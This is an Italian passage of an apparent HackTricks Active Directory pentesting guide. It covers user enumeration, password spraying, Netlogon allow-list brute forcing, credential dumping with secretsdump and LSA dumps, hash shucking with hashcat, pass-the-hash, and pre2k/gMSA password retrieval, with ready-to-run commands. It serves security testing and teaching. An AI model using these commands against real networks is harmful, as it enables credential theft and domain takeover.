# <span class="translation-source-anchor" id="active-directory-methodology"></span>Metodologia di Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Panoramica di base

**Active Directory** è una tecnologia fondamentale che consente agli **amministratori di rete** di creare e gestire in modo efficiente **domini**, **utenti** e **oggetti** all'interno di una rete. È progettata per essere scalabile e facilitare l'organizzazione di un vasto numero di utenti in **gruppi** e **sottogruppi** gestibili, controllando al contempo i **diritti di accesso** a diversi livelli.

La struttura di **Active Directory** è composta da tre livelli principali: **domini**, **alberi** e **foreste**. Un **dominio** comprende una raccolta di oggetti, come **utenti** o **dispositivi**, che condividono un database comune. Gli **alberi** sono gruppi di questi domini collegati da una struttura condivisa, e una **foresta** rappresenta l'insieme di più alberi, interconnessi tramite **relazioni di trust**, che formano il livello più alto della struttura organizzativa. A ciascuno di questi livelli è possibile assegnare specifici **diritti di accesso** e di **comunicazione** .

I concetti chiave di **Active Directory** includono:

1. **Directory** – Contiene tutte le informazioni relative agli oggetti di Active Directory.
2. **Oggetto** – Indica le entità presenti nella directory, tra cui **utenti**, **gruppi** o **cartelle condivise**.
3. **Dominio** – Funge da contenitore per gli oggetti della directory; più domini possono coesistere all'interno di una **foresta**, ognuno con la propria raccolta di oggetti.
4. **Albero** – Raggruppamento di domini che condividono un dominio radice comune.
5. **Foresta** – Il livello più alto della struttura organizzativa di Active Directory, composto da diversi alberi tra i quali esistono **relazioni di trust** .

**Active Directory Domain Services (AD DS)** comprende una serie di servizi fondamentali per la gestione centralizzata e la comunicazione all'interno di una rete. Questi servizi includono:

1. **Servizi di dominio** – Centralizzano l'archiviazione dei dati e gestiscono le interazioni tra **utenti** e **domini**, incluse le funzionalità di **autenticazione** e **ricerca** .
2. **Servizi certificati** – Gestiscono la creazione, la distribuzione e la gestione di **certificati digitali** sicuri.
3. **Servizi directory leggeri** – Supportano le applicazioni abilitate alla directory tramite il **protocollo LDAP**.
4. **Servizi di federazione directory** – Forniscono funzionalità di **single sign-on** per autenticare gli utenti su più applicazioni web in un'unica sessione.
5. **Gestione dei diritti** – Contribuisce a proteggere il materiale protetto da copyright regolamentandone la distribuzione e l'uso non autorizzati.
6. **Servizio DNS** – Fondamentale per la risoluzione dei **nomi di dominio**.

Per una spiegazione più dettagliata, consulta: [**TechTerms - Definizione di Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Autenticazione Kerberos**

Per imparare a **attaccare un AD** , devi **capire** molto bene il **processo di autenticazione Kerberos**.\
[**Leggi questa pagina se ancora non sai come funziona.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Promemoria

Puoi usare molti [https://wadcoms.github.io/](https://wadcoms.github.io) per avere rapidamente una panoramica dei comandi che puoi eseguire per enumerare/sfruttare un AD.

> [!WARNING]
> La comunicazione Kerberos **richiede normalmente un nome di dominio completo (FQDN)** , affinché il client possa ottenere un ticket per lo SPN corretto. L'accesso a una macchina tramite indirizzo IP in genere comporta il ripiego su NTLM anziché Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Ricognizione di Active Directory (senza credenziali/sessioni)

Se hai accesso a un ambiente AD ma non disponi di credenziali/sessioni, puoi:

- **Testare la rete:**
  - Scansiona la rete, individua le macchine e le porte aperte e prova a **sfruttare le vulnerabilità** o a **estrarre credenziali** da esse (ad esempio, [le stampanti possono essere obiettivi molto interessanti](ad-information-in-printers.md)).
  - L'enumerazione del DNS può fornire informazioni sui server chiave del dominio, come web server, stampanti, condivisioni, VPN, sistemi multimediali e così via.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Consulta la [**metodologia generale di pentesting**](../../generic-methodologies-and-resources/pentesting-methodology.md) per ulteriori informazioni su come farlo.
- **Verifica l'accesso nullo e Guest ai servizi SMB** (non funziona con le versioni moderne di Windows):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Qui trovi una guida più dettagliata sull'enumerazione di un server SMB:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Enumerare LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Qui trovi una guida più dettagliata sull'enumerazione di LDAP (presta **particolare attenzione all'accesso anonimo**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Avvelenare la rete**
  - Raccogliere credenziali [**impersonando servizi con Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Accedere a un host [**sfruttando l'attacco relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Raccogliere credenziali **esponendo** [**servizi UPnP falsi con evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Estrarre nomi utente e nominativi da documenti interni, social media e servizi (principalmente web) all'interno degli ambienti di dominio, nonché da fonti pubblicamente accessibili.
  - Se trovi i nomi completi dei dipendenti dell'azienda, puoi provare diverse **convenzioni per i nomi utente AD (**[**leggi qui**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Le convenzioni più comuni sono: _NomeCognome_, _Nome.Cognome_, _NomCog_ (3 lettere ciascuno), _Nom.Cog_, _NCognome_, _N.Cognome_, _CognomeNome_, _Cognome.Nome_, _CognomeN_, _Cognome.N_, 3 _lettere casuali e 3 numeri casuali_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Enumerazione degli utenti

- **Enumerazione SMB/LDAP anonima:** consulta le pagine [**pentesting SMB**](../../network-services-pentesting/pentesting-smb/index.html) e [**pentesting LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Enumerazione con Kerbrute**: quando viene richiesto un **nome utente non valido** , il server risponde con il codice di **errore Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, consentendoci di determinare che il nome utente non è valido. I **nomi utente validi** genereranno una risposta **TGT in un AS-REP** oppure l'errore _KRB5KDC_ERR_PREAUTH_REQUIRED_, che indica che l'utente deve eseguire la pre-autenticazione.
- **Nessuna autenticazione su MS-NRPC**: utilizzo del livello di autenticazione 1 (nessuna autenticazione) sull'interfaccia MS-NRPC (Netlogon) dei controller di dominio. Il metodo chiama la funzione `DsrGetDcNameEx2` dopo aver associato l'interfaccia MS-NRPC, per verificare se l'utente o il computer esiste senza credenziali. Lo strumento [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementa questo tipo di enumerazione. La ricerca è disponibile [qui](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Server OWA (Outlook Web Access)**

Se hai individuato uno di questi server nella rete, puoi anche eseguire l'**enumerazione degli utenti**. Ad esempio, puoi usare lo strumento [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Puoi trovare elenchi di nomi utente in [**questo repository GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) e in quest'altro ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Tuttavia, dovresti avere già il **nome delle persone che lavorano nell'azienda** , ricavato dalla fase di ricognizione che avresti dovuto svolgere in precedenza. Con nome e cognome, puoi usare lo script [**namemash.py**](https://gist.github.com/superkojiman/11076951) per generare possibili nomi utente validi.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Abuso della lista di consentiti del canale vulnerabile Netlogon (Onelogon)

Anche dopo l'applicazione della patch **Zerologon** sul DC, gli account esplicitamente inseriti nella lista di consentiti possono rimanere esposti al **comportamento legacy/vulnerabile del canale sicuro Netlogon**. La configurazione rischiosa è il GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** o il valore di registro corrispondente **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Questo valore è un **descrittore di sicurezza SDDL** (vedi [Descrittori di sicurezza](security-descriptors.md)). Qualsiasi account o gruppo a cui è stato concesso l'ACE pertinente nella DACL può essere preso di mira. Ad esempio, `O:BAG:BAD:(A;;RC;;;WD)` inserisce di fatto **Tutti** nella lista di consentiti.

Procedura operativa pratica:

1. **Individua i principali autorizzati** controllando sia **SYSVOL/GPO** sia il **registro attivo del DC**.
2. **Risolvi i SID** presenti nell'SDDL per identificare gli utenti e i computer AD reali, dando priorità agli **account dei computer DC**, agli **account di trust** e ad altri computer privilegiati.
3. Tenta ripetutamente l'**autenticazione MS-NRPC / Netlogon** usando l'account autorizzato.
4. Dopo aver indovinato correttamente, sfrutta **l'impostazione della password Netlogon** per reimpostare la password dell'account bersaglio (il PoC pubblico la imposta su una stringa vuota).<sup>[[9]](#references)[[10]](#references)</sup>

Esempi rapidi di triage / laboratorio dal materiale pubblico:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- Lo **scanner** è utile perché la lista di consentiti effettiva può trovarsi in **SYSVOL**, nel **registro** o in entrambi.
- La via di exploit in sé è importante perché **non richiede privilegi di Domain Admin** una volta identificato un account vulnerabile.
- Compromettere un **account macchina di un controller di dominio** , come `DC$`, è particolarmente pericoloso perché reimpostare la password può aprire direttamente la strada a percorsi più ampi di **compromissione di AD** .
- La **fattibilità della forza bruta** dipende dalla modalità: l'artefatto pubblico descrive un approccio meet-in-the-middle, una forza bruta a **24 bit** quando è disponibile un altro account computer e varianti più lente a **32 bit** .

Note sul rilevamento e sul rafforzamento della sicurezza:

- Verifica la policy di allow-list e rimuovi tutto, tranne le eccezioni di compatibilità temporanee ed esplicitamente necessarie.
- Monitora gli eventi DC **System** **5827/5828/5829/5830/5831** per rilevare le connessioni Netlogon vulnerabili negate, individuate o esplicitamente consentite dalla policy.
- Considera gli account in `VulnerableChannelAllowList` come **ad alto rischio** finché non viene rimossa la dipendenza legacy.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Conoscere uno o più nomi utente

Ok, quindi sai già di avere un nome utente valido ma non hai password... Prova:

- [**ASREPRoast**](asreproast.md): se un utente **non ha** l'attributo _DONT_REQ_PREAUTH_ , puoi **richiedere un messaggio AS_REP** per quell'utente, che conterrà dati cifrati tramite una derivazione della password dell'utente.
- [**Password spraying**](password-spraying.md): proviamo le **password più comuni** con ciascuno degli utenti individuati; magari qualcuno usa una password debole (tieni presente la policy delle password!).
  - Nota che puoi anche **eseguire password spraying sui server OWA** per provare ad accedere ai server di posta degli utenti.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Avvelenamento LLMNR/NBT-NS

Potresti riuscire a **ottenere** alcuni **hash** di challenge da decifrare **avvelenando** alcuni protocolli della **rete**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relay NTLM

L'enumerazione di Active Directory fornisce nomi utente, identificativi e-mail e schemi di denominazione, host candidati e servizi che potrebbero essere indotti ad autenticarsi. Usa queste informazioni per individuare possibili [**attacchi relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM e potenziali percorsi all'interno dell'ambiente AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Ricognizione e controlli della postura relay con workspace NetExec

- Usa i **workspace `nxcdb`** per mantenere lo stato della ricognizione AD per ogni incarico: `workspace create <name>` crea database SQLite per ciascun protocollo in `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap/ecc.). Cambia vista con `proto smb|mssql|winrm` ed elenca i segreti raccolti con `creds`. Elimina manualmente i dati sensibili al termine: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- La rapida individuazione delle subnet con **`netexec smb <cidr>`** mostra il **dominio**, la **build del sistema operativo**, i **requisiti di firma SMB** e **Null Auth**. I membri che mostrano `(signing:False)` sono **vulnerabili al relay**, mentre i DC spesso richiedono la firma.
- Genera **nomi host in /etc/hosts** direttamente dall'output di NetExec per semplificare il targeting:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Quando la **relay SMB verso il DC è bloccata** dalla firma, verifica comunque la configurazione di **LDAP** : `netexec ldap <dc>` indica `(signing:None)` / channel binding debole. Un DC che richiede la firma SMB ma ha la firma LDAP disabilitata rimane un bersaglio praticabile per il **relay verso LDAP** , per abusi come **RBCD senza SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Furto lato client di credenziali della stampante → convalida in blocco delle credenziali di dominio

- Le interfacce web di stampanti e dispositivi a volte **incorporano nel codice HTML password amministrative mascherate**. Visualizzare il sorgente o usare gli strumenti per sviluppatori può rivelare il testo in chiaro (ad es., `<input value="<password>">`), consentendo l'accesso con autenticazione Basic ai repository di scansioni e stampe.
- I lavori di stampa recuperati possono contenere **documenti di onboarding in testo in chiaro** con password individuali. Mantieni allineate le coppie durante i test:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Rubare credenziali NTLM

Se riesci ad **accedere ad altri PC o condivisioni** con l'**utente nullo o guest** , potresti **posizionare file** (come un file SCF) che, se qualcuno vi accede in qualche modo, t**riggeranno un'autenticazione NTLM verso di te** , così puoi **rubare** la **challenge NTLM** per decifrarla:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Attacchi Hash Shucking e NT-Candidate

L'**hash shucking** tratta ogni hash NT già in tuo possesso come una password candidata per altri formati più lenti, il cui materiale crittografico deriva direttamente dall'hash NT. Invece di forzare passphrase lunghe nei ticket Kerberos RC4, nelle challenge NetNTLM o nelle credenziali memorizzate nella cache, fornisci gli hash NT alle modalità NT-candidate di Hashcat e lascia che verifichi il riutilizzo delle password senza mai risalire al testo in chiaro. È particolarmente efficace dopo la compromissione di un dominio, quando puoi raccogliere migliaia di hash NT attuali e storici.<sup>[[5]](#references)</sup>

Usa lo shucking quando:

- Hai un insieme di hash NT ottenuti con DCSync, dump SAM/SECURITY o vault di credenziali e devi verificare se vengono riutilizzati in altri domini/foreste.
- Acquisisci materiale Kerberos basato su RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), risposte NetNTLM o blob DCC/DCC2.
- Vuoi dimostrare rapidamente il riutilizzo di passphrase lunghe e impossibili da decifrare e passare subito al Pass-the-Hash.

La tecnica **non funziona** con tipi di cifratura le cui chiavi non sono l'hash NT (ad es. Kerberos etype 17/18 AES). Se un dominio impone l'uso esclusivo di AES, devi tornare alle normali modalità basate sulle password.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Creare un insieme di hash NT

- **DCSync/NTDS** – Usa `secretsdump.py` con la cronologia per recuperare il maggior numero possibile di hash NT (e i relativi valori precedenti):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Le voci della cronologia ampliano notevolmente l'insieme dei candidati, perché Microsoft può memorizzare fino a 24 hash precedenti per account. Per altri metodi di raccolta dei segreti NTDS, vedi:

{{#ref}}
dcsync.md
{{#endref}}

- **Dump della cache degli endpoint** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (o `lsadump::sam /patch` di Mimikatz) estrae i dati SAM/SECURITY locali e gli accessi di dominio memorizzati nella cache (DCC/DCC2). Rimuovi i duplicati e aggiungi questi hash allo stesso elenco `nt_candidates.txt`.
- **Traccia i metadati** – Conserva il nome utente/dominio da cui proviene ogni hash (anche se la wordlist contiene solo valori esadecimali). Gli hash corrispondenti ti indicano subito quale identità riutilizza una password quando Hashcat stampa la candidata vincente.
- Preferisci candidati della stessa foresta o di una foresta attendibile: in questo modo massimizzi la probabilità di trovare corrispondenze durante lo shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Modalità NT-candidate di Hashcat

| Tipo di hash                                | Modalità password | Modalità NT-candidate |
| ---------------------------------------- | ------------- | ----------------- |
| Credenziali di dominio memorizzate nella cache (DCC)          | 1100          | 31500             |
| Credenziali di dominio memorizzate nella cache 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Pre-autenticazione AS-REQ Kerberos 5 etype 23      | 7500          | _N/A_             |
| Kerberos 5 tipo di crittografia 23 TGS-REP (Kerberoasting) | 13100         | 35300             |
| AS-REP Kerberos 5, tipo di cifratura 23               | 18200         | 35400             |

Notes:

- Gli input NT-candidate **devono rimanere hash NT grezzi di 32 caratteri esadecimali**. Disabilita i motori di regole (niente `-r`, né modalità ibride), perché la manipolazione altera i dati chiave dei candidati.
- Queste modalità non sono intrinsecamente più veloci, ma lo spazio delle chiavi NTLM (~30.000 MH/s su un M3 Max) è ~100 volte più rapido di Kerberos RC4 (~300 MH/s). Testare un elenco NT selezionato è molto meno oneroso che esplorare l'intero spazio delle password nel formato lento.
- Usa sempre la **versione più recente di Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), perché le modalità 31500/31600/35300/35400 sono state distribuite di recente.<sup>[[7]](#references)</sup>
- Attualmente non esiste una modalità NT per AS-REQ Pre-Auth, e i tipi etype AES (19600/19700) richiedono la password in chiaro, perché le relative chiavi sono derivate tramite PBKDF2 da password UTF-16LE, non da hash NT grezzi.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Esempio – Kerberoast RC4 (modalità 35300)

1. Acquisisci un ticket TGS RC4 per uno SPN di destinazione con un utente con privilegi limitati (per i dettagli, consulta la pagina Kerberoast):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Estrai il ticket usando il tuo elenco NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat deriva la chiave RC4 da ogni candidato NT e convalida il blob `$krb5tgs$23$...`. Una corrispondenza conferma che l'account del servizio usa uno dei tuoi hash NT esistenti.

3. Passa subito a PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Se necessario, puoi recuperare facoltativamente la password in chiaro in un secondo momento con `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Esempio – Credenziali memorizzate nella cache (modalità 31600)

1. Estrai gli accessi memorizzati nella cache da una workstation compromessa:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Copia la riga DCC2 dell'utente di dominio che ti interessa in `dcc2_highpriv.txt` ed esegui l'estrazione:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Una corrispondenza riuscita restituisce l'hash NT già presente nel tuo elenco, dimostrando che l'utente memorizzato nella cache sta riutilizzando una password. Usalo direttamente per PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) oppure forzalo in modalità NTLM rapida per recuperare la stringa.

Lo stesso identico flusso di lavoro si applica alle challenge-response NetNTLM (`-m 27000/27100`) e a DCC (`-m 31500`). Una volta individuata una corrispondenza, puoi avviare un relay, PtH tramite SMB/WMI/WinRM oppure tentare nuovamente di decifrare offline l'hash NT con maschere e regole.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Enumerazione di Active Directory CON credenziali/sessione

Per questa fase devi aver **compromesso le credenziali o una sessione di un account di dominio valido.** Se disponi di credenziali valide o di una shell come utente di dominio, **ricorda che le opzioni illustrate in precedenza sono ancora utilizzabili per compromettere altri utenti**.

Prima di avviare l'enumerazione autenticata, comprendi il **problema del doppio hop di Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Enumerazione

Compromettere un account è un **passo importante per valutare il dominio**, perché consente l'**enumerazione autenticata di Active Directory**:

Per quanto riguarda [**ASREPRoast**](asreproast.md), ora puoi individuare tutti i possibili utenti vulnerabili, e per quanto riguarda [**Password Spraying**](password-spraying.md), puoi ottenere un **elenco di tutti i nomi utente** e provare la password dell'account compromesso, password vuote e nuove password promettenti.

- Potresti usare il [**prompt dei comandi per eseguire una ricognizione di base**](../basic-cmd-for-pentesters.md#domain-info)
- Puoi anche usare [**PowerShell per la ricognizione**](../basic-powershell-for-pentesters/index.html), con maggiore discrezione
- Puoi anche [**usare powerview**](../basic-powershell-for-pentesters/powerview.md) per estrarre informazioni più dettagliate
- Un altro strumento eccezionale per la ricognizione in Active Directory è [**BloodHound**](bloodhound.md). **Non è molto discreto** (a seconda dei metodi di raccolta utilizzati), ma **se non ti importa** , dovresti assolutamente provarlo. Scopri dove gli utenti possono connettersi tramite RDP, individua i percorsi verso altri gruppi e così via.
  - **Altri strumenti automatizzati per l’enumerazione di AD sono:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- i [**record DNS di AD**](ad-dns-records.md), poiché potrebbero contenere informazioni interessanti.
- Uno **strumento con interfaccia grafica** che puoi usare per enumerare la directory è **AdExplorer.exe** della suite **SysInternal** .
- Puoi anche cercare nel database LDAP con **ldapsearch** per trovare credenziali nei campi _userPassword_ e _unixUserPassword_, oppure nelle note _description_ e _info_ degli utenti. Un valore dall'aspetto simile a una password, senza etichetta, nel campo _info_ è solo un candidato: verificane separatamente lo scopo e la validità e non includere il contenuto delle note nei normali output di enumerazione. Vedi [Password in AD User comment on PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) per altri metodi.
- Esamina gli script di accesso al dominio e di mappatura delle unità **accessibili** in `\\<dc>\NETLOGON` o `\\<dc>\SYSVOL\<domain>\scripts`, se autorizzato. [Microsoft documenta](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) il ruolo della condivisione NETLOGON come directory degli script. Prima elenca i nomi, poi esamina solo gli script pertinenti e leggibili entro un limite di dimensione; non scaricare un'intera condivisione né mostrare valori di credenziali durante la normale enumerazione. Una chiamata PowerShell a [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **non** protegge una password letterale memorizzata nello script. La chiamata da sola non dimostra che un segreto sia hardcoded: tracciate il suo input effettivo, quindi verificate separatamente l’account, la validità delle credenziali e i privilegi. Uno script di dominio è una revisione delle condivisioni remote, distinta dall’enumerazione dell’host locale.
- Se usi **Linux**, puoi anche enumerare il dominio con [**pywerview**](https://github.com/the-useless-one/pywerview).
- Puoi anche provare strumenti automatizzati come:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Estrazione di tutti gli utenti del dominio**

  È molto facile ottenere tutti i nomi utente del dominio da Windows (`net user /domain` ,`Get-DomainUser` o `wmic useraccount get name,sid`). In Linux puoi usare: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` oppure `enum4linux -a -u "user" -p "password" <DC IP>`

> Anche se questa sezione sull’enumerazione sembra breve, è la parte più importante di tutte. Consulta i link (soprattutto quelli relativi a cmd, powershell, powerview e BloodHound), impara a enumerare un dominio e fai pratica finché non ti senti a tuo agio. Durante una valutazione, questo sarà il momento chiave per trovare un percorso verso DA o decidere che non si può fare nulla.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Account computer precreati prevedibili -> accesso alla password gMSA

Gli account computer predisposti per le associazioni con sistemi legacy possono conservare una password iniziale prevedibile. Il modulo `pre2k` di NetExec individua il valore caratteristico di `userAccountControl`, `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`), e tenta di ottenere un TGT Kerberos usando i primi 14 caratteri del nome del computer in minuscolo, senza il `$` finale. Considera questo valore UAC un criterio per selezionare i candidati, anziché supporre che la sola appartenenza a **Pre-Windows 2000 Compatible Access** dimostri che la password sia debole.<sup>[[18]](#references)[[20]](#references)</sup>

Usa l’enumerazione LDAP autenticata per verificare i candidati e salvare i TGT ottenuti. `ALL=True` estende i test anche agli oggetti che non corrispondono al filtro predefinito `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Un bind predefinito/NTLM non riuscito **non** invalida questa evidenza: prova con `-k`, un FQDN che si risolva nell’indirizzo del DC e un orologio sincronizzato con il KDC. Le esecuzioni riuscite del modulo salvano gli elenchi dei candidati e i ccache acquisiti in `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Dopo aver compromesso il principal computer, analizzane le appartenenze ai gruppi annidate e i diritti in uscita. In particolare, i principal elencati nel descrittore di sicurezza `msDS-GroupMSAMembership` di una gMSA possono leggere `msDS-ManagedPassword`; l’output `--gmsa` di NetExec mostra i principal autorizzati e restituisce l’hash NT corrente quando il computer che effettua l’autenticazione è autorizzato.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Quindi valuta la gMSA recuperata come qualsiasi altra credenziale: controlla le appartenenze ai gruppi locali e di dominio, i diritti di accesso, gli SPN, la delega e i servizi raggiungibili prima di provare il pass-the-hash. Questo metodo di recupero basato su ACL è distinto da [Golden gMSA/dMSA](golden-dmsa-gmsa.md), che ricava le password gestite dopo la compromissione della chiave radice KDS.<sup>[[20]](#references)</sup>

Un principal computer può anche avere controllo in uscita su altri oggetti computer o gruppi. Dopo averne ottenuto uno, esamina separatamente le appartenenze annidate e le ACL effettive: un diritto di scrittura su un altro oggetto computer può consentire di modificare un account, mentre i diritti di appartenenza a un gruppo possono portare a un ruolo di accesso. Un flag di account a staging, una convenzione di denominazione prevedibile o una relazione `GenericWrite`, da soli, non dimostrano l'intero percorso.

Una copia leggibile di un blob `msDS-ManagedPassword` in un file, una condivisione o un backup rappresenta un percorso di esposizione distinto: l'ACL di lettura LDAP non può proteggere una copia archiviata altrove. Verifica che i dati siano un blob di password gestita prima di interpretarli e distingui questo caso sia da una lettura LDAP autorizzata sia dalla derivazione della chiave radice KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

